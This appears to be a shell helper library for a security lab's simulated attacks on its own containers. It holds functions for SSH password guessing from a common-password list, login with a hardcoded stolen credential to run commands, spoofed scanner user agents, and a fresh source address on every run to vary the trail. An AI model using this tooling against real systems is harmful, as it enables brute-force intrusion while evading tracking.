#!/bin/sh
# Shared helpers for the lab attacks. Every attack targets ONLY the lab's own containers.
# LEVEL=low|normal|high sets how much noise an attack makes; each run picks a fresh source
# address, usernames, passwords, paths and timing, so no two runs leave the same trail.
LEVEL=${LEVEL:-normal}
WEB=web01
SSHOPT="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o PreferredAuthentications=password -o ConnectTimeout=5 -o LogLevel=ERROR"
CREDS_USER=deploy
CREDS_PASS=Summer2026
STEP_TOTAL=${STEP_TOTAL:-1}
STEP_NOW=0

rand() { shuf -i "$1-$2" -n 1; }                      # a whole number from $1 to $2
pick() { n=$1; shift; printf '%s\n' "$@" | shuf -n "$n"; }   # n random items from the rest
nap() { sleep "$(rand 0 1).$(rand 1 9)"; }            # a short, uneven pause
by_level() { case "$LEVEL" in low) echo "$1" ;; high) echo "$3" ;; *) echo "$2" ;; esac; }
step() { STEP_NOW=$((STEP_NOW + 1)); echo "STEP $STEP_NOW/$STEP_TOTAL $*"; }
say() { echo "  $*"; }

# A new outside address for this run (203.0.113.100-199), added to the attacker's network card.
# Falls back to the attacker's fixed address if the container cannot add one.
new_ip() {
    for _ in 1 2 3 4 5; do
        ip_try="203.0.113.$(rand 100 199)"
        if ip addr add "$ip_try/24" dev eth0 2>/dev/null; then
            echo "$ip_try"; return
        fi
    done
    hostname -i | awk '{print $1}'
}
use_ip() {
    SRC=$(new_ip)
    say "attacking from $SRC"
}
drop_ips() { ip -4 addr show dev eth0 | awk '/inet 203\.0\.113\.1[0-9][0-9]\//{print $2}' | while read -r a; do ip addr del "$a" dev eth0 2>/dev/null; done; }
trap drop_ips EXIT

UA_LIST="Mozilla/5.0 (compatible; Nikto/2.5.0)
Mozilla/5.0 (compatible; LabScanner/1.0)
sqlmap/1.8.2#stable (https://sqlmap.org)
Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/128.0
curl/8.5.0
python-requests/2.32.3"
ua() { printf '%s\n' "$UA_LIST" | shuf -n 1; }

# One web request from this run's address. Prints the status code.
get() {
    curl -s -o /dev/null -w '%{http_code}' --interface "$SRC" -A "${AGENT:-$(ua)}" -g "http://$WEB$1"
}
hit() { code=$(get "$1"); say "GET $1 -> $code"; }

# One SSH attempt from this run's address. $1 host, $2 user, $3 password, $4 command (optional).
ssh_try() {
    sshpass -p "$3" ssh $SSHOPT -b "$SRC" "$2@$1" "${4:-true}" 2>/dev/null
}

# Wrong passwords against $1 (host) for users from $2.. ; how many depends on LEVEL.
guess() {
    host=$1; shift
    tries=$(by_level "$(rand 3 4)" "$(rand 7 12)" "$(rand 18 26)")
    say "guessing $tries passwords on $host"
    i=0
    while [ "$i" -lt "$tries" ]; do
        user=$(pick 1 "$@")
        pw=$(pick 1 123456 password qwerty letmein Welcome1 admin123 changeme P@ssw0rd iloveyou \
                    dragon monkey 1q2w3e4r Passw0rd! summer2025 Winter2026 root toor test)
        ssh_try "$host" "$user" "$pw"
        say "ssh $user@$host password '$pw' -> denied"
        i=$((i + 1))
        nap
    done
}

# Log in with the stolen password, then run $2 on $1.
break_in() {
    if ssh_try "$1" "$CREDS_USER" "$CREDS_PASS" "$2"; then
        say "ssh $CREDS_USER@$1 -> logged in"
    else
        say "ssh $CREDS_USER@$1 -> failed"
    fi
}
done_attack() { echo "DONE $*"; }
